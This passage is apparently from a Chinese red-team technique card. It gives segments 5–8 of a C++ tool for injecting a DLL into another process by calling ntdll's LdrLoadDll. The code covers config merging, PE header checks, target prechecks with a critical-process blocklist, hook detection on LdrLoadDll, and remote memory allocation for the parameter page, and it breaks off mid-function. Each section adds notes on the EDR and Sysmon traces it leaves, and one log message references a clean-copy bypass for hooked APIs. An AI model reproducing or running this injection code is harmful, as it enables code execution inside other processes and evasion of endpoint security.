本段实现 D02 第 3.2 节的文件层：`resolveConfigPath` 按 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` 确定路径，`readConfigText` 以只读共享方式分块读取并限制 1 MiB（默认路径缺失跳过文件层并记 WARN，显式指定缺失退出 1、拒绝访问退出 4），`loadJsonLayer` 拒绝 UTF-8 BOM、非 UTF-8 与非法 JSON 并提取三个已知字段与未知字段名。JSON 语法错误、空文件、重复键与尾随内容统一归 `E_JSON`（退出 3）。

```cpp
// LdrLoadDll反射调用注入.cpp 第 5/12 段：配置路径解析、文件读取与 JSON 层
// JsonLayer：JSON 文件层提取结果；badType/pidOutOfRange 由上层映射到 E_VERIFY / E_ARG。
struct JsonLayer {
    bool present = false;
    bool hasPid = false, hasDll = false, hasLevel = false;
    bool badType = false, pidOutOfRange = false;
    uint64_t pid = 0;
    std::string dll, level;
    std::vector<std::string> unknown;
    std::string pathUtf8;
};
// resolveConfigPath：按 CLI > CSKF_CONFIG > 编译默认确定宽字符路径、日志用 UTF-8 路径与是否显式指定。
void resolveConfigPath(const Options& o, std::wstring& pathW, std::string& pathUtf8, bool& explicitFlag) {
    explicitFlag = false;
    std::string chosen;
    // 命令行 --config 优先且视为显式指定
    if (o.explicitConfig) {
        chosen = o.configPath;
        explicitFlag = true;
    } else if (const char* env = std::getenv("CSKF_CONFIG")) {
        // 环境变量 CSKF_CONFIG 非空同样视为显式指定；空值与未设置等价
        if (*env) {
            chosen = acpToUtf8(env);
            if (chosen.empty()) throw CardError(1, "E_ARG", "CSKF_CONFIG is not valid text");
            explicitFlag = true;
        }
    }
    // 前两层都没有时使用编译期默认路径，允许文件缺失并跳过 JSON 层
    if (!explicitFlag) chosen = CSKF_CONFIG_DEFAULT;
    pathUtf8 = chosen;
    // 路径统一转 UTF-16 供 CreateFileW 打开；非法 UTF-8 路径按参数错误拒绝
    if (!utf8ToWide(chosen, pathW)) throw CardError(1, "E_ARG", "config path is not valid UTF-8");
}
// readConfigText：只读打开配置并分块读取至上限 1 MiB；默认缺失返回空并置 present=false 且记 WARN。
std::string readConfigText(const std::wstring& pathW, bool explicitFlag, bool& present) {
    present = false;
    HANDLE h = CreateFileW(pathW.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            // 显式指定的配置缺失按 E_ARG 退出；默认路径缺失只记 WARN 并跳过文件层
            if (explicitFlag) throw CardError(1, "E_ARG", "explicit config not found");
            emitLog(kWarn, "WARN", "config.load", 1, "default config missing; skipped", winErr(e).c_str());
            return {};
        }
        // 拒绝访问单独归 E_PERM(4)，其他打开失败归 E_INTERNAL(2)
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    }
    std::string data;
    BYTE buf[4096];
    DWORD got = 0;
    for (;;) {
        // 分块读取，避免一次性按文件大小分配大缓冲
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError();
            CloseHandle(h);  // 读失败先关句柄再抛异常，避免句柄泄漏
            if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
            throw CardError(2, "E_INTERNAL", "config read failed: " + winErr(e));
        }
        if (got == 0) break;
        // 累计超过 1 MiB 立即拒绝，不把超大文件读入内存
        if (data.size() + got > kMaxConfigBytes) {
            CloseHandle(h);
            throw CardError(3, "E_JSON", "config exceeds 1 MiB");
        }
        data.append(reinterpret_cast<const char*>(buf), got);
    }
    CloseHandle(h);
    present = true;
    return data;
}
// loadJsonLayer：读取并校验 JSON 文本，提取三个已知字段与未知字段名；文件层缺失时返回 present=false。
JsonLayer loadJsonLayer(const std::wstring& pathW, bool explicitFlag) {
    JsonLayer layer;
    layer.pathUtf8 = wideToUtf8(pathW);
    std::string text = readConfigText(pathW, explicitFlag, layer.present);
    if (!layer.present) return layer;
    // 拒绝 UTF-8 BOM（EF BB BF），再逐码点校验 UTF-8 编码
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
        throw CardError(3, "E_JSON", "config has UTF-8 BOM");
    if (!validUtf8(text)) throw CardError(3, "E_JSON", "config is not UTF-8");
    // 严格解析顶层对象；空文件、非法语法、重复键、尾随内容统一归 E_JSON
    JsonDoc doc(text);
    if (!doc.parse()) throw CardError(3, "E_JSON", "config JSON invalid");
    layer.hasPid = doc.hasPid;
    layer.hasDll = doc.hasDll;
    layer.hasLevel = doc.hasLevel;
    layer.badType = doc.badType;
    layer.pidOutOfRange = doc.pidOutOfRange;
    layer.pid = doc.pid;
    layer.dll = doc.dll;
    layer.level = doc.level;
    layer.unknown = doc.unknown;
    return layer;
}
```

条件：见卡头前提；配置示例与测试路径只使用隔离靶场临时目录、回环默认值与占位符；`open`/`CreateFileW` 只读配置，不修改文件；显式路径不存在或指向目录按错误返回。
检测/噪声：读取配置会访问文件系统（主机审计/EDR 上可能出现文件读取记录），不连接网络；错误消息只含 Win32 错误码与固定短语，不打印配置正文或字段值；未知字段留到第 6 段在日志阈值确定后记 WARN。

### 6. 四层配置合并、DLL 路径与 PE 头校验

本段完成 D02 第 2、3、6 节的配置注入：`isDriveAbsoluteDllPath` 校验 `<INJECT_DLL>` 为本机盘符绝对路径、≤260 字符、无 `..` 段、扩展名 `.dll`；`inspectDllPe` 只读打开文件读取前 4 KiB，核对 DOS/NT 签名与 x64 PE32+（`Machine=0x8664`、`OptionalHeader.Magic=0x20B`），不加载该 DLL；`loadRuntimeConfig` 按 `命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏` 合并 `target_pid`/`inject_dll`/`log_level`，正式运行要求显式提供 PID 与 DLL，拒绝 PID 0/4/当前进程，并在设置日志阈值后校验文件、输出 `dll.checked` 与未知字段 WARN，返回 `Config`。

```cpp
// LdrLoadDll反射调用注入.cpp 第 6/12 段：四层配置合并、DLL 路径与 PE 头校验
// Config：校验后的运行配置；injectDllUtf8 供日志与桩构造，injectDllW 供 UNICODE_STRING 填充。
struct Config {
    uint32_t targetPid = 0;
    std::string injectDllUtf8;
    std::wstring injectDllW;
    std::string logLevel = "INFO";
    std::string configPathUtf8;
    bool jsonLoaded = false;
    bool stubRowLayout = false, keepRemote = false, strictLdr = false, selftest = false;
    uint32_t timeoutMs = kDefaultTimeoutMs;
};
// envNonEmpty：读取环境变量；未设置或空串返回 nullptr（D02 规定空值不覆盖下层）。
const char* envNonEmpty(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? v : nullptr;
}
// isDriveAbsoluteDllPath：检查 DLL 路径为本机盘符绝对路径、≤260 字符、无非法字符与 .. 段、以 .dll 结尾。
bool isDriveAbsoluteDllPath(const std::wstring& w, std::string& reason) {
    if (w.empty() || w.size() > kMaxPathChars) {
        reason = "dll path length must be 1..260 chars";
        return false;
    }
    // 拒绝控制字符、路径非法字符与内嵌 NUL
    for (wchar_t c : w) {
        if (c == L'\0' || c < 0x20 || c == L'*' || c == L'?' || c == L'"' ||
            c == L'<' || c == L'>' || c == L'|') {
            reason = "dll path contains invalid character";
            return false;
        }
    }
    // 必须是 "X:\" 或 "X:/" 形式的本机驱动器绝对路径（不接受 UNC 网络路径与相对路径）
    const bool alpha = (w[0] >= L'A' && w[0] <= L'Z') || (w[0] >= L'a' && w[0] <= L'z');
    if (!alpha || w.size() < 4 || w[1] != L':' || (w[2] != L'\\' && w[2] != L'/')) {
        reason = "dll path must be drive-letter absolute local path";
        return false;
    }
    // 逐段扫描路径，拒绝 ".." 段，避免通过相对段越出预期目录
    std::wstring seg;
    for (size_t i = 3; i <= w.size(); ++i) {
        const bool sep = (i == w.size() || w[i] == L'\\' || w[i] == L'/');
        if (sep) {
            if (seg == L"..") {
                reason = "dll path must not contain .. segment";
                return false;
            }
            seg.clear();
        } else {
            seg += w[i];
        }
    }
    // 扩展名必须为 .dll（大小写不敏感）
    if (w.size() < 5 || lowerWide(w.substr(w.size() - 4)) != L".dll") {
        reason = "dll path must end with .dll";
        return false;
    }
    return true;
}
// inspectDllPe：只读打开 DLL 读取前 4 KiB，校验 MZ/PE 签名、x64 Machine 与 PE32+ Magic；不加载也不执行 DLL。
void inspectDllPe(const std::wstring& pathW) {
    // 先看文件属性：不存在按 E_NOT_FOUND(1)、目录按 E_ARG(1)、访问被拒按 E_PERM(4)
    DWORD attrs = GetFileAttributesW(pathW.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", "dll file not found");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "dll path access denied");
        throw CardError(2, "E_INTERNAL", "GetFileAttributesW failed: " + winErr(e));
    }
    if (attrs & FILE_ATTRIBUTE_DIRECTORY) throw CardError(1, "E_ARG", "dll path is a directory");
    // 只读共享打开，只读取头部 4 KiB；不映射、不加载该 DLL
    HANDLE h = CreateFileW(pathW.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", "dll file not found");
        throwWin32(e, "CreateFileW(dll)");
    }
    BYTE buf[4096] = {};
    DWORD got = 0;
    const BOOL ok = ReadFile(h, buf, sizeof(buf), &got, nullptr);
    const DWORD e = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok) throwWin32(e, "ReadFile(dll)");
    // 头部不足 DOS 头、缺 MZ 签名或 PE 头越出 4 KiB 均按校验失败拒绝
    if (got < sizeof(IMAGE_DOS_HEADER)) throw CardError(3, "E_VERIFY", "dll too small to be PE");
    IMAGE_DOS_HEADER dos{};
    std::memcpy(&dos, buf, sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE) throw CardError(3, "E_VERIFY", "dll missing MZ signature");
    if (dos.e_lfanew < 0 || static_cast<size_t>(dos.e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > got)
        throw CardError(3, "E_VERIFY", "dll PE header outside first 4 KiB");
    // 拷贝到局部结构避免未对齐访问；核对 PE 签名、x64 Machine 与 PE32+ Magic
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, buf + dos.e_lfanew, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE) throw CardError(3, "E_VERIFY", "dll missing PE signature");
    if (nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        throw CardError(3, "E_VERIFY", "dll is not x64 PE32+");
}
// loadRuntimeConfig：合并四层配置并校验；设置 g_logLevel 后检查 DLL 文件并记 dll.checked 与未知字段 WARN。
Config loadRuntimeConfig(const Options& o) {
    Config cfg;
    cfg.stubRowLayout = o.stubRowLayout;
    cfg.keepRemote = o.keepRemote;
    cfg.strictLdr = o.strictLdr;
    cfg.selftest = o.selftest;
    cfg.timeoutMs = o.timeoutMs;
    // 1) 确定配置路径并读取 JSON 文件层；已知字段类型不符在合并前直接拒绝
    std::wstring pathW;
    std::string pathUtf8;
    bool explicitConfig = false;
    resolveConfigPath(o, pathW, pathUtf8, explicitConfig);
    JsonLayer layer = loadJsonLayer(pathW, explicitConfig);
    cfg.configPathUtf8 = pathUtf8;
    cfg.jsonLoaded = layer.present;
    if (layer.badType) throw CardError(3, "E_VERIFY", "config field type mismatch");
    // 2) target_pid：CLI > CSKF_TARGET_PID > target_pid > 编译期默认宏；记录是否显式提供
    bool explicitPid = false;
    if (o.cliPid) {
        cfg.targetPid = o.targetPid;
        explicitPid = true;
    } else if (const char* env = envNonEmpty("CSKF_TARGET_PID")) {
        // 环境变量解析失败按 D02 第 3.2 节第 4 步归 E_VERIFY(3)
        uint32_t v = 0;
        if (!parseU32(env, v)) throw CardError(3, "E_VERIFY", "CSKF_TARGET_PID must be decimal uint32");
        cfg.targetPid = v;
        explicitPid = true;
    } else if (layer.hasPid) {
        // JSON 纯整数超 uint32 归 E_ARG(1)；负号/小数/指数已在解析器置 badType 并归 E_VERIFY
        if (layer.pidOutOfRange) throw CardError(1, "E_ARG", "target_pid out of uint32 range");
        cfg.targetPid = static_cast<uint32_t>(layer.pid);
        explicitPid = true;
    } else {
        cfg.targetPid = CSKF_TARGET_PID_DEFAULT;
    }
    // 3) log_level：CLI > CSKF_LOG_LEVEL > log_level > 默认；枚举非法归 E_ARG(1)
    std::string level;
    if (o.cliLogLevel) level = o.logLevel;
    else if (const char* env = envNonEmpty("CSKF_LOG_LEVEL")) {
        level = acpToUtf8(env);
        if (level.empty()) throw CardError(1, "E_ARG", "CSKF_LOG_LEVEL is not valid text");
    } else if (layer.hasLevel) level = layer.level;
    else level = CSKF_LOG_LEVEL_DEFAULT;
    if (levelOf(level.c_str()) < 0)
        throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    // 4) inject_dll：CLI > CSKF_INJECT_DLL > inject_dll > 默认；统一转 UTF-16 供 UNICODE_STRING 使用
    std::string dll;
    bool explicitDll = false;
    if (o.cliDll) {
        dll = o.injectDll;
        explicitDll = true;
    } else if (const char* env = envNonEmpty("CSKF_INJECT_DLL")) {
        dll = acpToUtf8(env);
        if (dll.empty()) throw CardError(1, "E_ARG", "CSKF_INJECT_DLL is not valid text");
        explicitDll = true;
    } else if (layer.hasDll) {
        dll = layer.dll;
        explicitDll = true;
    } else {
        dll = CSKF_INJECT_DLL_DEFAULT;
    }
    if (dll.empty()) throw CardError(1, "E_ARG", "inject_dll must not be empty");
    cfg.injectDllUtf8 = dll;
    if (!utf8ToWide(dll, cfg.injectDllW))
        throw CardError(3, "E_VERIFY", "inject_dll is not valid UTF-8");
    // 正式运行必须由命令行、环境变量或 JSON 显式提供 PID 与 DLL，禁止仅凭占位符默认值动作
    if ((!explicitPid || !explicitDll) && !o.selftest)
        throw CardError(1, "E_ARG", "formal run requires explicit target_pid and inject_dll");
    // 5) 语义校验：PID 避开 0/4/当前进程；DLL 路径必须为本机盘符绝对 .dll 路径
    if (cfg.targetPid == 0 || cfg.targetPid == 4 || cfg.targetPid == GetCurrentProcessId())
        throw CardError(1, "E_ARG", "target_pid must not be 0, 4 or current process");
    std::string reason;
    if (!isDriveAbsoluteDllPath(cfg.injectDllW, reason)) throw CardError(1, "E_ARG", reason);
    // 6) 校验通过后设置日志阈值，再做只读文件校验与 WARN 记录（只记字段名不记值）
    cfg.logLevel = level;
    g_logLevel = levelOf(level.c_str());
    if (explicitDll) {
        inspectDllPe(cfg.injectDllW);
        emitLog(kInfo, "INFO", "dll.checked", 0,
                "dll PE header checked: x64 PE32+ " + cfg.injectDllUtf8);
    }
    for (const std::string& key : layer.unknown)
        emitLog(kWarn, "WARN", "config.unknown", 0, "unknown config field ignored: " + key);
    return cfg;
}
```

条件：见卡头前提；`<INJECT_DLL>` 须为自备同架构测试 DLL 的绝对路径，程序只读取其 PE 头与加载头 4 KiB，不加载、不执行该文件；`--selftest` 下未显式提供路径时跳过文件存在性检查，只做格式校验。
检测/噪声：读取配置与 DLL 头部会产生本地文件读取记录，不产生网络、线程或目标内存事件；`dll.checked` 与 `config.unknown` 只含路径/字段名，不输出文件内容；正式运行缺显式 PID/DLL 时在合并阶段退出 1，不调用任何进程 API。

### 7. 目标进程预检、ntdll 校验与 LdrLoadDll 解析

本段实现预检与本地解析：`precheckTarget` 用 `PROCESS_QUERY_LIMITED_INFORMATION` 句柄读取目标完整映像名、拒绝系统关键映像名，并用 `IsWow64Process2` 确认目标是原生 AMD64（WOW64/32 位或非 AMD64 退出 3）；`isNtdllFromSystem32` 核对已加载 `ntdll` 路径在系统目录内；`moduleContains` 解析本地模块 `SizeOfImage` 确认 `LdrLoadDll` 地址落在 `ntdll` 映像范围；`resolveLdrLoadDll` 读取入口前 16 字节探查 `E9`/`FF 25`/`CC`/`EB`/`E8` 等常见内联钩子特征，命中记 `ldr.hook_suspect` 警告，`--strict-ldr` 下退出 3。

```cpp
// LdrLoadDll反射调用注入.cpp 第 7/12 段：目标进程预检、ntdll 校验与 LdrLoadDll 解析
// LdrApi：本地 ntdll 模块句柄、LdrLoadDll 绝对地址与序言探查结果；地址在生成远端桩时写为 imm64。
struct LdrApi {
    HMODULE ntdll = nullptr;
    uint64_t ldrLoadDll = 0;
    bool suspectHook = false;
};
// isCriticalImage：按小写基名比对系统关键进程黑名单；命中返回 true，用于在分配任何远端内存前拒绝目标。
bool isCriticalImage(const std::wstring& baseLower) {
    // 名单覆盖内核/会话/服务/凭据等关键映像；只防误操作，目标改名可绕过但隔离由靶场保证
    static const wchar_t* kNames[] = {
        L"system", L"registry", L"memcompression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"lsaiso.exe", L"dwm.exe"
    };
    for (const wchar_t* n : kNames) {
        if (baseLower == n) return true;
    }
    return false;
}
// precheckTarget：用只读查询句柄确认目标存在、非关键进程且为原生 x64；失败按 D02 分类抛 CardError。
void precheckTarget(uint32_t pid) {
    // 预检句柄只需 PROCESS_QUERY_LIMITED_INFORMATION(0x1000)，与主句柄分开申请
    HANDLE q = OpenProcess(kAccessQuery, FALSE, pid);
    if (!q) {
        DWORD e = GetLastError();
        // PID 不存在/已退出归参数错误(1)，权限不足归 E_PERM(4)，其余归内部错误(2)
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_ARG", "target pid invalid or exited");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "OpenProcess(precheck) denied");
        throw CardError(2, "E_INTERNAL", "OpenProcess(precheck) failed: " + winErr(e));
    }
    // 读取完整映像路径；失败先关查询句柄再按错误码分类
    wchar_t buf[kMaxPathChars] = {};
    DWORD n = kMaxPathChars;
    if (!QueryFullProcessImageNameW(q, 0, buf, &n)) {
        DWORD e = GetLastError();
        CloseHandle(q);
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "QueryFullProcessImageNameW denied");
        throw CardError(2, "E_INTERNAL", "QueryFullProcessImageNameW failed: " + winErr(e));
    }
    std::wstring image(buf, n);
    const size_t sep = image.find_last_of(L"\\/");
    const std::wstring base = lowerWide(sep == std::wstring::npos ? image : image.substr(sep + 1));
    // 命中关键进程黑名单时记 target.reject 并在任何分配前退出 1
    if (isCriticalImage(base)) {
        CloseHandle(q);
        emitLog(kWarn, "WARN", "target.reject", 1, "system-critical target rejected: " + wideToUtf8(base));
        throw CardError(1, "E_ARG", "refuse system-critical target image");
    }
    // IsWow64Process2 同时给出目标是否为 WOW64(processMachine) 与本机原生架构(nativeMachine)
    USHORT processMachine = 0, nativeMachine = 0;
    if (!IsWow64Process2(q, &processMachine, &nativeMachine)) {
        DWORD e = GetLastError();
        CloseHandle(q);
        throw CardError(2, "E_INTERNAL", "IsWow64Process2 failed: " + winErr(e));
    }
    CloseHandle(q);
    // 目标为 WOW64/32 位或非 AMD64 时拒绝，本卡只支持原生 x64 目标
    if (processMachine != IMAGE_FILE_MACHINE_UNKNOWN)
        throw CardError(3, "E_VERIFY", "target is WOW64/32-bit; x64 target required");
    if (nativeMachine != IMAGE_FILE_MACHINE_AMD64)
        throw CardError(3, "E_VERIFY", "target native machine is not AMD64");
    emitLog(kDebug, "DEBUG", "target.info", 0,
            "target precheck ok: image=" + wideToUtf8(image) + " arch=AMD64");
}
// isNtdllFromSystem32：核对已加载 ntdll 模块路径位于系统目录下，防止 DLL 搜索顺序劫持。
bool isNtdllFromSystem32(HMODULE mod) {
    wchar_t p[kMaxPathChars] = {}, s[kMaxPathChars] = {};
    // 模块路径或系统目录任一查询失败即视为不可信来源
    if (!GetModuleFileNameW(mod, p, static_cast<DWORD>(kMaxPathChars)) ||
        !GetSystemDirectoryW(s, static_cast<DWORD>(kMaxPathChars)))
        return false;
    std::wstring lp = lowerWide(p), ls = lowerWide(s);
    // 系统目录补齐反斜杠并严格比较前缀，避免同前缀目录误匹配
    if (ls.empty() || ls.back() != L'\\') ls += L'\\';
    return lp.size() > ls.size() && lp.compare(0, ls.size(), ls) == 0;
}
// moduleContains：解析本地模块 DOS/NT 头取 SizeOfImage，判断 addr 是否落在该模块映像范围内。
bool moduleContains(HMODULE mod, uint64_t addr, uint64_t& imageBaseOut, uint64_t& sizeOut) {
    if (!mod) return false;
    auto* base = reinterpret_cast<const BYTE*>(mod);
    IMAGE_DOS_HEADER dos{};
    std::memcpy(&dos, base, sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE) return false;
    // 拷贝 NT 头到局部结构，避免未对齐访问
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, base + dos.e_lfanew, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE) return false;
    uint64_t b = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(mod));
    uint64_t sz = nt.OptionalHeader.SizeOfImage;
    imageBaseOut = b;
    sizeOut = sz;
    // 以模块基址为下界、基址加 SizeOfImage 为上界做半开区间判断
    return addr >= b && addr < b + sz;
}
// resolveLdrLoadDll：取 ntdll!LdrLoadDll 绝对地址并探查序言特征；命中疑似钩子默认告警、严格模式退出 3。
LdrApi resolveLdrLoadDll(bool strictLdr) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) throw CardError(2, "E_INTERNAL", "GetModuleHandleW(ntdll.dll) failed");
    // 核对 ntdll 来自 System32，拒绝被路径劫持的模块
    if (!isNtdllFromSystem32(ntdll))
        throw CardError(3, "E_VERIFY", "ntdll.dll is not loaded from System32");
    emitLog(kDebug, "DEBUG", "api.ntdll", 0, "ntdll module loaded from System32");
    FARPROC proc = GetProcAddress(ntdll, "LdrLoadDll");
    if (!proc) throw CardError(3, "E_VERIFY", "ntdll!LdrLoadDll export missing");
    uint64_t addr = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(proc));
    uint64_t base = 0, size = 0;
    // 地址必须落在 ntdll 映像范围内，防止导出表被改写指向外部跳板
    if (!moduleContains(ntdll, addr, base, size))
        throw CardError(3, "E_VERIFY", "LdrLoadDll address outside ntdll image");
    // 读取入口前 16 字节探查常见内联钩子/热补丁特征：E9 rel32、EB rel8、CC 断点、E8 call、FF 25 间接跳转
    uint8_t pro[16] = {};
    std::memcpy(pro, reinterpret_cast<const void*>(static_cast<uintptr_t>(addr)), sizeof(pro));
    const bool suspect = pro[0] == 0xE9 || pro[0] == 0xEB || pro[0] == 0xCC ||
                         pro[0] == 0xE8 || (pro[0] == 0xFF && pro[1] == 0x25);
    std::vector<uint8_t> head(pro, pro + 8);
    emitLog(kDebug, "DEBUG", "api.ldr", 0,
            "LdrLoadDll resolved: addr=" + hexVal(addr) + " ntdll_base=" + hexVal(base) +
            " module_size=" + hexVal(size) + " prologue=" + hexBytes(head) +
            " suspect=" + (suspect ? "1" : "0"));
    // 命中疑似钩子：默认记 WARN 并继续（目标侧可能是不同钩子或未钩），--strict-ldr 下拒绝继续
    if (suspect) {
        emitLog(kWarn, "WARN", "ldr.hook_suspect", 3,
                "LdrLoadDll prologue matches inline hook pattern; clean-copy approach see R-C2X-35");
        if (strictLdr)
            throw CardError(3, "E_VERIFY", "LdrLoadDll prologue suspicious under --strict-ldr");
    }
    LdrApi api;
    api.ntdll = ntdll;
    api.ldrLoadDll = addr;
    api.suspectHook = suspect;
    return api;
}
```

条件：见卡头前提；本段另需目标为系统原生 AMD64 进程且 `IsWow64Process2` 可用（Windows 10/11）；`resolveLdrLoadDll` 在注入端进程内执行，只读模块路径、导出表与入口字节，不去钩也不改写 `ntdll`。
检测/噪声：`OpenProcess(0x1000)` 在主机上产生一条 Sysmon 10 `ProcessAccess`（`GrantedAccess=0x1000`），命中关键进程时会立即关闭句柄并退出；`GetProcAddress` 与入口字节读取为进程内只读操作，无独立系统事件；`ldr.hook_suspect` 仅为本地序言启发式，可能被合法热补丁或安全产品钩子触发，不能单独定性。

### 8. 参数页构造、布局校验与远端分配写入

本段实现远端参数块的数据面：`packParamPage` 在本地 4 KiB 缓冲中按第 1 段常量填充 `UNICODE_STRING`（`Length=字符数×2`、`MaximumLength=Length+2`、`Buffer=remoteBase+0x20`）、清零的 `outSlot`、保留区与带结尾 `NUL` 的 UTF-16 全路径；`validateParamLayout` 在写入前核对远端 16 字节对齐、长度字段自洽、Buffer 偏移与页界，失败抛 `E_VERIFY`；`allocAndWriteParams` 执行 `VirtualAllocEx(MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 分配两页，整页写入 4096 字节参数页，任一步失败先 `VirtualFreeEx` 回收再抛出，成功后记录 `alloc.ok`、`layout.check` 与 `param.write`。

```cpp
// LdrLoadDll反射调用注入.cpp 第 8/12 段：参数页构造、布局校验与远端分配写入
// ParamLayout：本地记录的 UNICODE_STRING 字段与远端路径地址，供布局校验与日志使用。
struct ParamLayout {
    uint16_t length = 0, maximumLength = 0;
    size_t pathChars = 0;
    uint64_t remoteBuffer = 0;
};
// writeU16Le：在 page 的 off 处按小端写入 16 位值，供 UNICODE_STRING 前两个字段使用。
void writeU16Le(std::vector<uint8_t>& page, size_t off, uint16_t v) {
    page[off] = static_cast<uint8_t>(v & 0xFF);
    page[off + 1] = static_cast<uint8_t>((v >> 8) & 0xFF);
}
// writeU64Le：在 page 的 off 处按小端写入 64 位值，供 UNICODE_STRING.Buffer 指针字段使用。
void writeU64Le(std::vector<uint8_t>& page, size_t off, uint64_t v) {
    for (int i = 0; i < 8; ++i) page[off + i] = static_cast<uint8_t>((v >> (8 * i)) & 0xFF);
}
// packParamPage：在本地 4 KiB 缓冲中填充 UNICODE_STRING(0x00)、outSlot(0x10)、保留区(0x18) 与 UTF-16 路径(0x20)。
// 输入 pathW 与 remoteBase，输出填充后的 page 与 layout；路径非法或越出数据页返回 false。
bool packParamPage(const std::wstring& pathW, uint64_t remoteBase, std::vector<uint8_t>& page, ParamLayout& layout) {
    // 路径非空且不超过 260 字符，含结尾 NUL 不得越出第 0 页
    if (pathW.empty() || pathW.size() > kMaxPathChars) return false;
    const size_t chars = pathW.size();
    const size_t bytes = chars * sizeof(wchar_t);
    if (kOffPathBuffer + bytes + sizeof(wchar_t) > kDataPageSize) return false;
    // 路径中不得嵌 NUL，否则 Length 与真实字符串长度不一致
    for (wchar_t c : pathW) {
        if (c == L'\0') return false;
    }
    page.assign(kDataPageSize, 0);  // 整页清零：outSlot 与保留区自然为 0
    // 填 UNICODE_STRING：Length 不含结尾 NUL，MaximumLength 含结尾 NUL，Buffer 指向远端 0x20 偏移
    layout.pathChars = chars;
    layout.length = static_cast<uint16_t>(bytes);
    layout.maximumLength = static_cast<uint16_t>(bytes + sizeof(wchar_t));
    layout.remoteBuffer = remoteBase + kOffPathBuffer;
    writeU16Le(page, kOffUnicodeString, layout.length);
    writeU16Le(page, kOffUnicodeString + 2, layout.maximumLength);
    writeU64Le(page, kOffUnicodeString + 8, layout.remoteBuffer);
    // 把 UTF-16 路径拷入 0x20，并显式写入结尾 NUL（两个零字节）
    std::memcpy(page.data() + kOffPathBuffer, pathW.data(), bytes);
    page[kOffPathBuffer + bytes] = 0;
    page[kOffPathBuffer + bytes + 1] = 0;
    return true;
}
// validateParamLayout：核对远端 UNICODE_STRING 对齐、长度字段、Buffer 位置与页界；失败抛 CardError(3,"E_VERIFY")。
void validateParamLayout(const ParamLayout& li, uint64_t remoteBase, const std::wstring& pathW) {
    // remoteBase 必须 16 字节对齐，确保位于 +0x00 的 UNICODE_STRING 满足指针对齐
    if (remoteBase == 0 || (remoteBase % 16) != 0)
        throw CardError(3, "E_VERIFY", "remote UNICODE_STRING is not 16-byte aligned");
    // Length/MaximumLength 必须为偶数、Length<=MaximumLength，且与路径字符数一致
    if (li.pathChars != pathW.size() || li.pathChars == 0 || li.pathChars > kMaxPathChars)
        throw CardError(3, "E_VERIFY", "param layout path char count mismatch");
    if ((li.length % 2) != 0 || (li.maximumLength % 2) != 0 ||
        li.length != static_cast<uint16_t>(pathW.size() * sizeof(wchar_t)) ||
        li.maximumLength != static_cast<uint16_t>(li.length + sizeof(wchar_t)))
        throw CardError(3, "E_VERIFY", "UNICODE_STRING length fields invalid");
    // Buffer 必须等于 remoteBase+0x20，路径加 NUL 不得越出数据页
    if (li.remoteBuffer != remoteBase + kOffPathBuffer)
        throw CardError(3, "E_VERIFY", "UNICODE_STRING buffer offset mismatch");
    if (li.remoteBuffer + li.maximumLength > remoteBase + kDataPageSize)
        throw CardError(3, "E_VERIFY", "UNICODE_STRING buffer exceeds data page");
}
// allocAndWriteParams：VirtualAllocEx 两页 RW，写参数页并校验布局；失败时回收刚分配的远端页再抛出。
uint64_t allocAndWriteParams(HANDLE proc, const std::wstring& pathW, ParamLayout& layout) {
    // 一次分配两页：第 0 页参数、第 1 页代码桩；PAGE_READWRITE 先写入，桩页稍后改 RX
    LPVOID remote = VirtualAllocEx(proc, nullptr, kRemoteSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) throwWin32(GetLastError(), "VirtualAllocEx");
    const uint64_t remoteBase = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(remote));
    // 局部 lambda 负责失败回滚，只在本次函数内持有远端基址时使用，避免二次释放
